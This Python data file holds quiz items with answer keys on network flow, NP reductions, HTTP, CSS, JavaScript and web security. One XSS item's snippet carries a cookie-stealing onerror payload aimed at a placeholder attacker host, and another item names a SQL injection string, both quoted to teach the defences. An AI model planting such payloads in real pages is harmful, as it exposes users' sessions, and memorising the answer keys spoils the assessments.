        "topic_slug": "come355-network-flow-string-np",
        "question_text": (
            "Why does Ford-Fulkerson insert **backward residual edges** with capacity `f(u, v)` "
            "whenever `f(u, v) > 0` flow is pushed along directed edge `(u, v)`?"
        ),
        "code_snippet": (
            "c_f(u, v) = c(u, v) - f(u, v)   # remaining forward capacity\n"
            "c_f(v, u) = f(u, v)             # backward cancellation capacity"
        ),
        "option_a": (
            "To let later augmenting paths cancel/reroute an earlier greedy flow commitment on "
            "`(u, v)` without violating conservation or capacity constraints"
        ),
        "option_b": "To convert directed graphs into undirected graphs before running Prim's algorithm",
        "option_c": "Because backward edges double the maximum flow value",
        "option_d": "Only to handle negative edge capacities",
        "correct_option": AnswerOption.A,
        "explanation": (
            "An early augmenting path may route flow through a cross-edge that blocks two better "
            "paths; pushing `delta` along backward residual edge `(v, u)` decreases `f(u, v)` by "
            "`delta` and redirects that flow toward `t`."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "question_text": (
            "To prove that a new decision problem `X` (already shown to be in `NP`) is "
            "**`NP`-complete** using known `NP`-complete problem `3-SAT`, which polynomial-time "
            "reduction direction is required?"
        ),
        "code_snippet": None,
        "option_a": "Reduce `X <=_p 3-SAT` (transform every instance of `X` into a `3-SAT` formula)",
        "option_b": "Reduce `X <=_p 2-SAT`",
        "option_c": "Show that a brute-force algorithm for `X` takes `O(2^n)` time",
        "option_d": (
            "Reduce `3-SAT <=_p X` (transform every `3-SAT` formula `phi` in polynomial time into "
            "an instance `f(phi)` of `X` such that `phi` is satisfiable iff `f(phi) in X`)"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Reversing the reduction is the classic trap: `X <=_p 3-SAT` only shows `X` is *no "
            "harder* than `3-SAT` (which already holds since `X in NP`). Proving `3-SAT <=_p X` "
            "shows `X` is *at least as hard* as every problem in `NP` (`NP`-hard)."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "question_text": (
            "What can go wrong with generic Ford-Fulkerson (choosing arbitrary DFS augmenting paths) "
            "on integer capacities `U`, and how does **Edmonds-Karp** fix it?"
        ),
        "code_snippet": None,
        "option_a": "DFS Ford-Fulkerson outputs an invalid flow exceeding edge capacities",
        "option_b": "Edmonds-Karp replaces residual graphs with dynamic programming in `O(V + E)`",
        "option_c": "Edmonds-Karp chooses maximum-bottleneck paths via Bellman-Ford in `O(V^2)`",
        "option_d": (
            "Arbitrary augmenting paths can take `O(E * |f*|)` (`O(E U)`, pseudo-polynomial) "
            "augmentations, whereas Edmonds-Karp uses BFS shortest unweighted paths to guarantee "
            "strictly polynomial `O(V E^2)` time"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Alternating `1`-unit augmentations across a tiny cross-edge between two `U`-capacity "
            "paths takes `2U` iterations under poor DFS choices; BFS shortest augmenting paths "
            "monotonically non-decrease residual distances, bounding augmentations to `O(V E)` and "
            "runtime to `O(V E^2)`."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    # --- COME 373 Unit 1: come373-http-html-css-responsive (6 questions: A:2, B:1, C:2, D:1) ---
    {
        "topic_slug": "come373-http-html-css-responsive",
        "question_text": (
            "According to RFC 9110 HTTP semantics, which pair correctly contrasts `PUT` and `POST` "
            "with respect to **idempotency**?"
        ),
        "code_snippet": None,
        "option_a": (
            "`PUT` is idempotent (repeating the identical request leaves resource state the same as "
            "applying it once), whereas `POST` is NOT guaranteed idempotent"
        ),
        "option_b": "`POST` is safe and idempotent, whereas `PUT` is neither",
        "option_c": "Both `GET` and `POST` are safe read-only methods",
        "option_d": "`DELETE` is not idempotent in HTTP semantics",
        "correct_option": AnswerOption.A,
        "explanation": (
            "`GET`/`HEAD`/`OPTIONS` are safe and idempotent; `PUT` and `DELETE` are idempotent "
            "(replacing or deleting a target URI repeatedly yields the same intended server state), "
            "whereas `POST` can create duplicate orders/records on retry unless an idempotency key is used."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "question_text": (
            "Which CSS property changes width/height calculations so that `width: 320px; padding: 16px; "
            "border: 2px solid` keeps the element's total outer border-box width at `320px` instead of `356px`?"
        ),
        "code_snippet": (
            ".card {\n"
            "  width: 320px;\n"
            "  padding: 16px;\n"
            "  border: 2px solid #dce6df;\n"
            "}"
        ),
        "option_a": "`display: inline-flex;`",
        "option_b": "`box-sizing: border-box;`",
        "option_c": "`overflow: clip;`",
        "option_d": "`box-sizing: content-box;`",
        "correct_option": AnswerOption.B,
        "explanation": (
            "Browser default `content-box` adds horizontal padding (`32px`) and border (`4px`) "
            "outside `width` (`356px` total); `box-sizing: border-box` includes padding and border "
            "inside the declared `320px` width."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "question_text": (
            "Between the four unlayered CSS selectors below targeting the same `<a id=\"cta\" "
            "class=\"btn primary\">` element, which rule has the highest CSS `(A, B, C)` specificity?"
        ),
        "code_snippet": (
            "/* 1 */ nav ul li a.btn.primary:hover { color: green; }\n"
            "/* 2 */ #cta { color: navy; }\n"
            "/* 3 */ a[href].btn.primary { color: teal; }\n"
            "/* 4 */ body main section a.btn { color: black; }"
        ),
        "option_a": "Rule 1 (`0, 3, 4`)",
        "option_b": "Rule 3 (`0, 3, 1`)",
        "option_c": "Rule 2 (`#cta`, specificity `1, 0, 0`)",
        "option_d": "Rule 4 (`0, 1, 4`)",
        "correct_option": AnswerOption.C,
        "explanation": (
            "CSS compares specificity lexicographically as `(IDs, classes/attributes/pseudo-classes, "
            "elements/pseudo-elements)`: a single ID selector `(1, 0, 0)` outweighs any finite "
            "number of class `(0, 3, 4)` or element selectors."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "question_text": (
            "For keyboard and assistive-technology accessibility (WCAG 4.1.2 / 2.1.1), why should "
            "an interactive action trigger be written as `<button type=\"button\">Save</button>` "
            "rather than `<div onClick={save}>Save</div>`?"
        ),
        "code_snippet": None,
        "option_a": "`<div>` elements cannot be styled with Flexbox or CSS Grid",
        "option_b": "`<button>` automatically submits via WebSockets without JavaScript",
        "option_c": (
            "Native `<button>` provides built-in `button` role, Tab focusability, `Enter`/`Space` "
            "activation, and `disabled` semantics without fragile custom ARIA/keyboard shims"
        ),
        "option_d": "React ignores `onClick` handlers attached to `<div>` elements",
        "correct_option": AnswerOption.C,
        "explanation": (
            "A clickable `<div>` is invisible to keyboard `Tab` navigation, lacks `Enter`/`Space` "
            "activation, and has no semantic button role in the accessibility tree; native "
            "`<button type=\"button\">` supplies all of these automatically."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "question_text": (
            "Why does a browser send an automatic HTTP `OPTIONS` preflight request before issuing "
            "`fetch('https://api.example.com/items', { method: 'POST', headers: { 'Content-Type': "
            "'application/json', 'Authorization': 'Bearer ...' } })` from `https://app.example.org`?"
        ),
        "code_snippet": (
            "Origin: https://app.example.org\n"
            "Access-Control-Request-Method: POST\n"
            "Access-Control-Request-Headers: authorization, content-type"
        ),
        "option_a": (
            "Because cross-origin requests with non-safelisted headers (`Authorization`, "
            "`Content-Type: application/json`) are non-simple under CORS and require server "
            "permission (`Access-Control-Allow-Origin` / `Allow-Headers`) before sending the payload"
        ),
        "option_b": "Because every cross-origin `GET` and `POST` request always triggers `OPTIONS`",
        "option_c": "To negotiate TLS 1.3 cipher suites at the application layer",
        "option_d": "Because `fetch()` defaults to `OPTIONS` when `method` is uppercase",
        "correct_option": AnswerOption.A,
        "explanation": (
            "Legacy HTML `<form>`s could only send `application/x-www-form-urlencoded`, "
            "`multipart/form-data`, or `text/plain` without custom headers; JSON `Content-Type` "
            "and `Authorization` exceed CORS simple-request rules, so the browser preflights "
            "with `OPTIONS` first."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "question_text": (
            "In CSS Grid, a `900px`-wide container has `grid-template-columns: repeat(auto-fit, "
            "minmax(250px, 1fr))` with `gap: 20px` and holds **two** child cards. How does "
            "`auto-fit` behave compared with `auto-fill`?"
        ),
        "code_snippet": (
            ".cards {\n"
            "  display: grid;\n"
            "  width: 900px;\n"
            "  gap: 20px;\n"
            "  grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));\n"
            "}"
        ),
        "option_a": "`auto-fit` forces a horizontal scrollbar whenever fewer than 3 items exist",
        "option_b": "`auto-fit` and `auto-fill` always produce identical column widths",
        "option_c": "`auto-fit` stacks the two cards vertically into 1 column",
        "option_d": (
            "Three `250px` tracks fit (`3*250 + 2*20 = 790 <= 900`), `auto-fit` collapses the "
            "empty 3rd track to `0px` so the 2 cards expand (`440px` each), whereas `auto-fill` "
            "keeps the empty 3rd track (`~286.7px` per column)"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Both `auto-fit` and `auto-fill` compute 3 candidate tracks in `900px`; `auto-fill` "
            "preserves empty tracks so the 2 items occupy two-thirds of the row, while `auto-fit` "
            "collapses empty tracks so the 2 `1fr` tracks share `(900 - 20) / 2 = 440px` each."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    # --- COME 373 Unit 2: come373-javascript-dom-async-spa (6 questions: A:1, B:2, C:1, D:2) ---
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "question_text": (
            "A server responds to `const res = await fetch('/api/v1/items/999')` with HTTP "
            "`404 Not Found` and a JSON error body. Does `await fetch(...)` throw an exception?"
        ),
        "code_snippet": (
            "const res = await fetch('/api/v1/items/999'); // HTTP 404 Not Found\n"
            "console.log(res.status, res.ok);"
        ),
        "option_a": "Yes — `fetch()` rejects on any status code `>= 400`",
        "option_b": (
            "No — `fetch()` resolves normally with `res.status === 404` and `res.ok === false`; "
            "it only rejects on network failures or aborted requests"
        ),
        "option_c": "Yes — `fetch()` rejects on `4xx` but resolves on `5xx`",
        "option_d": "`res` is `null` whenever HTTP status is not `200`",
        "correct_option": AnswerOption.B,
        "explanation": (
            "Unlike Axios, native `fetch()` treats any completed HTTP exchange (including `404` "
            "and `500`) as a resolved `Response`; callers must explicitly inspect `if (!res.ok)`."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "question_text": (
            "In DOM **event delegation**, why attach one `click` listener on `<ul id=\"todo-list\">` "
            "(checking `event.target.closest('button.delete')`) instead of attaching 500 separate "
            "listeners on each `<button>`?"
        ),
        "code_snippet": (
            "todoList.addEventListener('click', (e) => {\n"
            "  const btn = e.target.closest('button.delete');\n"
            "  if (btn) removeTodo(btn.dataset.id);\n"
            "});"
        ),
        "option_a": (
            "Click events bubble up from descendants to `<ul id=\"todo-list\">`, reducing listener "
            "memory overhead and automatically handling dynamically added `<li>` items"
        ),
        "option_b": "`click` events never fire directly on `<button>` elements",
        "option_c": "`closest()` stops default form submission automatically",
        "option_d": "Event delegation works only during the capture phase (`{ capture: true }`)",
        "correct_option": AnswerOption.A,
        "explanation": (
            "Because `click` bubbles from the clicked descendant up the DOM tree, one container "
            "listener handles both current and future dynamically rendered children cleanly via "
            "`event.target.closest(...)`."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "question_text": (
            "What exact sequence of strings is logged to the console by the JavaScript event-loop "
            "snippet below?"
        ),
        "code_snippet": (
            "console.log('A');\n"
            "setTimeout(() => console.log('B'), 0);\n"
            "Promise.resolve().then(() => console.log('C'));\n"
            "console.log('D');"
        ),
        "option_a": "`A`, `B`, `C`, `D`",
        "option_b": "`A`, `C`, `D`, `B`",
        "option_c": "`A`, `D`, `C`, `B`",
        "option_d": "`A`, `D`, `B`, `C`",
        "correct_option": AnswerOption.C,
        "explanation": (
            "Synchronous stack code runs to completion first (`A`, then `D`), then the event loop "
            "drains the entire **microtask queue** (`Promise.then` -> `C`) before dequeuing the "
            "next **macrotask/task** (`setTimeout` -> `B`)."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "question_text": (
            "Three independent API calls (`fetchProfile()`, `fetchProgress()`, `fetchBookmarks()`) "
            "each take `200 ms`. Compare sequential `await` versus `Promise.all`:"
        ),
        "code_snippet": (
            "// Version 1\n"
            "const a = await fetchProfile();\n"
            "const b = await fetchProgress();\n"
            "const c = await fetchBookmarks();\n\n"
            "// Version 2\n"
            "const [a, b, c] = await Promise.all([fetchProfile(), fetchProgress(), fetchBookmarks()]);"
        ),
        "option_a": "Both take `~600 ms` because JavaScript is single-threaded",
        "option_b": "Version 1 takes `~200 ms` and Version 2 takes `~600 ms`",
        "option_c": "`Promise.all` ignores rejections and returns `undefined` for failed requests",
        "option_d": (
            "Version 1 serializes network waits (`~600 ms` wall time), whereas Version 2 dispatches "
            "all three requests concurrently (`~200 ms` wall time) and fast-fails if any rejects"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "While JS execution is single-threaded, browser network I/O runs concurrently; "
            "sequential `await` delays starting request 2 until request 1 finishes (`~600 ms`), "
            "whereas `Promise.all` overlaps all three network round-trips (`~200 ms`)."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "question_text": (
            "Compare Loop 1 (`var`) and Loop 2 (`let`) below after `10 ms` elapses. What do they "
            "append to `out1` and `out2`?"
        ),
        "code_snippet": (
            "const out1 = [], out2 = [];\n"
            "for (var i = 0; i < 3; i++) setTimeout(() => out1.push(i), 10);\n"
            "for (let j = 0; j < 3; j++) setTimeout(() => out2.push(j), 10);"
        ),
        "option_a": "`out1 = [0, 1, 2]` and `out2 = [0, 1, 2]`",
        "option_b": (
            "`out1 = [3, 3, 3]` (one function-scoped `i` shared by all closures) and "
            "`out2 = [0, 1, 2]` (a fresh block-scoped `j` binding per iteration)"
        ),
        "option_c": "`out1 = [2, 2, 2]` and `out2 = [0, 1, 2]`",
        "option_d": "`out1 = [3, 3, 3]` and `out2 = [3, 3, 3]`",
        "correct_option": AnswerOption.B,
        "explanation": (
            "`var i` creates one single binding mutated until `i === 3` before any timer callback "
            "fires (`[3, 3, 3]`), whereas ECMAScript `for (let j ...)` creates a fresh lexical "
            "binding for each loop iteration (`[0, 1, 2]`)."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "question_text": (
            "When rendering untrusted user comment text `comment` into the DOM without HTML "
            "markup, why is `node.textContent = comment` safe against DOM-based XSS whereas "
            "`node.innerHTML = comment` is vulnerable?"
        ),
        "code_snippet": (
            'const comment = \'<img src="x" onerror="fetch(`https://evil.example/`+document.cookie)">\';\n'
            "node.textContent = comment; // vs node.innerHTML = comment;"
        ),
        "option_a": "`textContent` strips `<` and `>` characters using a regular expression",
        "option_b": "`innerHTML` only executes `<script>` tags, never `<img onerror=...>` handlers",
        "option_c": "`textContent` automatically sends a Content-Security-Policy header",
        "option_d": (
            "`textContent` inserts a literal DOM `Text` node without invoking the HTML parser, "
            "whereas `innerHTML` parses markup and executes inline event handlers like `onerror`"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Note that HTML5 does not execute `<script>` inserted via `innerHTML`, *but* `<img "
            "src=x onerror=...>` and `<svg onload=...>` DO execute immediately when parsed by "
            "`innerHTML`! Assigning `textContent` bypasses HTML parsing altogether."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    # --- COME 373 Unit 3: come373-backend-rest-db-security (6 questions: A:2, B:1, C:1, D:2 -> total COME 373 = A:5, B:4, C:4, D:5) ---
    {
        "topic_slug": "come373-backend-rest-db-security",
        "question_text": (
            "Which HTTP status code pair distinguishes **unauthenticated** (missing/invalid "
            "credentials) from **unauthorized / forbidden** (authenticated as `STUDENT`, but "
            "requesting an `ADMIN`-only endpoint)?"
        ),
        "code_snippet": None,
        "option_a": "`401 Unauthorized` (unauthenticated) vs `403 Forbidden` (authenticated, insufficient role)",
        "option_b": "`400 Bad Request` vs `404 Not Found`",
        "option_c": "`403 Forbidden` (unauthenticated) vs `401 Unauthorized` (insufficient role)",
        "option_d": "`422 Unprocessable Content` vs `409 Conflict`",
        "correct_option": AnswerOption.A,
        "explanation": (
            "Despite its historic name, HTTP `401 Unauthorized` indicates missing or invalid "
            "authentication (`WWW-Authenticate`), whereas `403 Forbidden` means the server knows "
            "who the caller is (`STUDENT`) and refuses permission (`RBAC`)."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "question_text": (
            "Why do parameterized SQL queries (`SELECT * FROM users WHERE email = :email`) prevent "
            "SQL injection even when `:email` contains `' OR '1'='1`?"
        ),
        "code_snippet": (
            '-- Vulnerable: f"SELECT * FROM users WHERE email = \'{email}\'"\n'
            "-- Safe:       SELECT * FROM users WHERE email = :email"
        ),
        "option_a": "The database driver deletes single quotes from `:email` before querying",
        "option_b": (
            "The SQL query AST/execution plan is compiled with fixed placeholders first, and bound "
            "parameter values are transmitted separately as pure scalar data (never re-parsed as SQL syntax)"
        ),
        "option_c": "Parameterized queries encrypt strings using SHA-256",
        "option_d": "PostgreSQL ignores `OR` clauses inside `WHERE` predicates",
        "correct_option": AnswerOption.B,
        "explanation": (
            "Prepared/parameterized protocols separate code from data on the wire: the SQL grammar "
            "tree is already fixed before parameter binding, so `' OR '1'='1` is matched literally "
            "as an email string rather than altering the `WHERE` AST."
        ),
        "difficulty": DifficultyLevel.BEGINNER,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "question_text": (
            "A session cookie is issued with `Set-Cookie: sid=abc; HttpOnly; Secure; SameSite=Lax`. "
            "What specific threats do `HttpOnly` and `SameSite=Lax` mitigate?"
        ),
        "code_snippet": "Set-Cookie: sid=9f81c2e4; Path=/; HttpOnly; Secure; SameSite=Lax",
        "option_a": "`HttpOnly` blocks HTTPS downgrade; `SameSite=Lax` blocks SQL injection",
        "option_b": "`HttpOnly` blocks server logs; `SameSite=Lax` blocks `document.cookie`",
        "option_c": (
            "`HttpOnly` hides the cookie from JavaScript `document.cookie` (limiting XSS token theft), "
            "and `SameSite=Lax` withholds the cookie on cross-site state-changing `POST`/`PUT` requests (mitigating CSRF)"
        ),
        "option_d": "Both attributes encrypt the cookie payload on the client",
        "correct_option": AnswerOption.C,
        "explanation": (
            "`HttpOnly` prevents client-side scripts from reading `sid` during an XSS exploit, "
            "`Secure` restricts transmission to HTTPS, and `SameSite=Lax` blocks cross-site "
            "subresource/form `POST` CSRF while allowing top-level safe link navigation."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "question_text": (
            "A client holds a JWT `{ \"sub\": \"u1\", \"role\": \"STUDENT\" }` signed with `HS256`. "
            "Remembering that JWT header + payload are Base64URL-encoded (NOT encrypted), what "
            "happens if an attacker decodes the payload, changes `\"role\"` to `\"ADMIN\"`, and "
            "re-sends the token?"
        ),
        "code_snippet": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<modified-payload>.<original-signature>",
        "option_a": (
            "Anyone can read the unencrypted payload, so secrets must never be stored in JWT claims, "
            "but the server rejects the tampered token (`401`) because `HMAC-SHA256(header.payload, SECRET)` no longer matches"
        ),
        "option_b": "Base64URL cannot be decoded without the server's `SECRET_KEY`",
        "option_c": "The server accepts `role: ADMIN` as long as `exp` has not expired",
        "option_d": "JWT signatures protect confidentiality but not integrity",
        "correct_option": AnswerOption.A,
        "explanation": (
            "JWS (`HS256`/`RS256`) provides **integrity and authenticity**, not confidentiality: "
            "claims are readable in cleartext after Base64URL decoding, while any 1-bit change in "
            "header or payload invalidates the cryptographic signature."
        ),
        "difficulty": DifficultyLevel.INTERMEDIATE,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "question_text": (
            "An endpoint fetches 50 `Topic` rows (`1` query) and then lazily accesses "
            "`topic.resources` inside a Python loop, triggering `50` additional `SELECT` queries. "
            "What is this ORM anti-pattern and how does SQLAlchemy 2.0 solve it?"
        ),
        "code_snippet": (
            "topics = session.scalars(select(Topic).limit(50)).all()  # 1 query\n"
            "for t in topics:\n"
            "    counts[t.slug] = len(t.resources)                    # +50 lazy queries!"
        ),
        "option_a": "Phantom read; solved only by `SERIALIZABLE` isolation",
        "option_b": "Cartesian explosion; solved by removing foreign keys",
        "option_c": "Deadlock cycle; solved by `SELECT ... FOR UPDATE`",
        "option_d": (
            "The **N+1 query problem** (`51` round-trips); solved by eager loading "
            "(`selectinload(Topic.resources)` / `joinedload`) or an aggregated `COUNT ... GROUP BY` query"
        ),
        "correct_option": AnswerOption.D,
        "explanation": (
            "Lazy-loading a relationship inside a loop over `N` parent rows issues `1 + N` database "
            "round-trips; `selectinload(Topic.resources)` fetches all child rows in one batched "
            "`WHERE topic_id IN (...)` second query (`2` queries total)."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
    {
        "topic_slug": "come373-backend-rest-db-security",
        "question_text": (
            "Authenticated student `alice` (`user_id = 10`) calls `GET /api/v1/attempts/42`, and "
            "the backend returns `bob`'s attempt (`student_id = 99`) because it queried `WHERE "
            "attempt_id = 42` without checking ownership. Which OWASP API Security Top 10 flaw is this?"
        ),
        "code_snippet": (
            "# Vulnerable query:\n"
            "attempt = db.get(TestAttempt, attempt_id)  # missing: attempt.student_id == current_user.user_id"
        ),
        "option_a": "Server-Side Request Forgery (`SSRF`)",
        "option_b": "Cross-Site Request Forgery (`CSRF`)",
        "option_c": "SQL Injection (`SQLi`)",
        "option_d": "Broken Object Level Authorization (`BOLA` / `IDOR`)",
        "correct_option": AnswerOption.D,
        "explanation": (
            "Passing authentication (`401` check) and role check (`STUDENT`) is insufficient when "
            "object IDs are referenced directly: omitting `attempt.student_id == current_user.user_id` "
            "is Broken Object Level Authorization (`BOLA`, API1:2023 / `IDOR`)."
        ),
        "difficulty": DifficultyLevel.ADVANCED,
    },
]
